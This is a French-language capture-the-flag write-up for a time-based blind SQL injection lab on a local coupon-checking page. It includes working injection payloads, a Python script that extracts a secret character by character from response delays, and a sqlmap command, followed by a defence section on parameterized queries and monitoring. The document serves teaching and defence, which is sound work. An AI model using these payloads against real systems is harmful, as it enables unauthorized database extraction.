# Le Sablier de l'Alchimiste — Injection SQL (Blind Temporelle)

Challenge cible : **http://localhost:5010/** (Vérificateur de coupon). Pas de compte requis.

## Résumé

Ici, la page renvoie **toujours exactement la même réponse**, quel que soit le code promo testé
ou le résultat de la requête SQL exécutée derrière. Aucun contenu ne change, aucun statut
Disponible/Indisponible — rien. Le seul signal qui te reste : **le temps que met le serveur à
répondre**. C'est la forme la plus difficile (et la plus lente à exploiter) d'injection SQL, mais
elle fonctionne dès que la requête est construite par concaténation, peu importe ce que l'appli
affiche ensuite.

## Sous-types

### Time-based (ce challenge)
Tu injectes une fonction qui force une pause (`SLEEP(n)`) **uniquement si** une condition est
vraie. Si la réponse met ~n secondes de plus à arriver, la condition était vraie. Si elle répond
normalement, elle était fausse. Tu reconstruis le flag en mesurant des délais, un bit à la fois.

### Pourquoi c'est "pire" pour l'attaquant (mais pas pour le site)
Boolean-based lit une réponse immédiate (rapide). Time-based doit **attendre** à chaque requête —
extraire un flag de 40 caractères peut prendre plusieurs minutes, voire des heures sur une vraie
cible avec un délai de 5 secondes. C'est volontairement le dernier recours d'un attaquant, mais
ça reste fonctionnel même quand l'appli ne révèle STRICTEMENT rien d'autre.

## Comment ça marche

Le serveur fait l'équivalent de :

```python
query = "SELECT discount FROM coupons WHERE code = '%s'" % code
db.execute(query).fetchone()   # le résultat n'est jamais utilisé dans la réponse
return "Merci, votre code a été transmis."   # texte TOUJOURS identique
```

> Note technique : la base de ce challenge est SQLite, qui n'a pas de `SLEEP()` natif. Une
> fonction SQL `SLEEP(n)` a été enregistrée manuellement côté serveur pour que tu puisses utiliser
> exactement la syntaxe MySQL que tu retrouveras sur une vraie cible (`AND SLEEP(5)`). Les délais
> sont plafonnés à 8 secondes par requête pour ne pas bloquer le service.

## 1. Confirmer l'injection (test de délai brut)

```bash
time curl -s --get "http://localhost:5010/" --data-urlencode "code=x' OR SLEEP(3)-- " -o /dev/null
# -> doit prendre ~3 secondes de plus que d'habitude
```

Si la réponse revient immédiatement malgré le `SLEEP(3)`, soit la syntaxe est mal fermée (essaie
`--+` ou `#` selon le moteur), soit le paramètre n'est pas injectable.

## 2. Extraire un bit d'information conditionnel

Le vrai outil ici, c'est un `CASE WHEN` : ne dormir QUE si la condition est vraie.

```bash
time curl -s --get "http://localhost:5010/" \
  --data-urlencode "code=x' OR (SELECT CASE WHEN substr((SELECT value FROM secrets WHERE id=1),1,1)='C' THEN SLEEP(2) ELSE 0 END)-- " \
  -o /dev/null
# -> ~2s de plus si le 1er caractère du flag est 'C', réponse immédiate sinon
```

## 3. Automatiser l'extraction complète

```python
import requests, string, time

URL = "http://localhost:5010/"
charset = string.ascii_letters + string.digits + "{}_!"
flag = ""
DELAY = 1.5   # suffisant pour distinguer nettement d'un aller-retour réseau normal

for i in range(1, 50):
    found = None
    for c in charset:
        payload = (
            "x' OR (SELECT CASE WHEN substr((SELECT value FROM secrets WHERE id=1),%d,1)='%s' "
            "THEN SLEEP(%s) ELSE 0 END)-- "
        ) % (i, c, DELAY)
        t0 = time.time()
        requests.get(URL, params={"code": payload})
        elapsed = time.time() - t0
        if elapsed >= DELAY * 0.8:
            found = c
            break
    if not found:
        break
    flag += found
    print(flag)
    if flag.endswith("}"):
        break
print("FLAG:", flag)
```

Même principe qu'en boolean-blind, mais le signal est un délai au lieu d'un texte — et chaque
caractère coûte, au pire, `len(charset) * DELAY` secondes au lieu d'une poignée de millisecondes.

## 4. Automatiser avec sqlmap

```bash
sqlmap -u "http://localhost:5010/?code=WELCOME10" --technique=T --dump --time-sec=2
```

`--technique=T` force le mode time-based (sqlmap ajuste lui-même le seuil de détection du délai
par rapport au temps de réponse de base, pour éviter les faux positifs dus au réseau).

## Défense

- Toujours la même correction : **requêtes paramétrées**, sans exception :

```python
query = "SELECT discount FROM coupons WHERE code = ?"
db.execute(query, (code,)).fetchone()
```

- Masquer complètement le résultat (comme ce challenge) **ne protège de rien** : le temps
  d'exécution d'une requête reste une fuite d'information exploitable tant que la requête
  elle-même est injectable.
- Des délais d'exécution anormalement longs et répétés depuis la même IP sont un signal de
  détection fiable côté monitoring (bien plus net que pour du boolean-blind, qui ressemble à du
  trafic normal) — surveille les temps de réponse par endpoint, pas seulement les codes d'erreur.
- Un timeout applicatif strict (ex: 2 secondes max par requête SQL) limite l'ampleur du canal,
  sans corriger la faille, mais rend l'extraction horriblement lente pour l'attaquant.
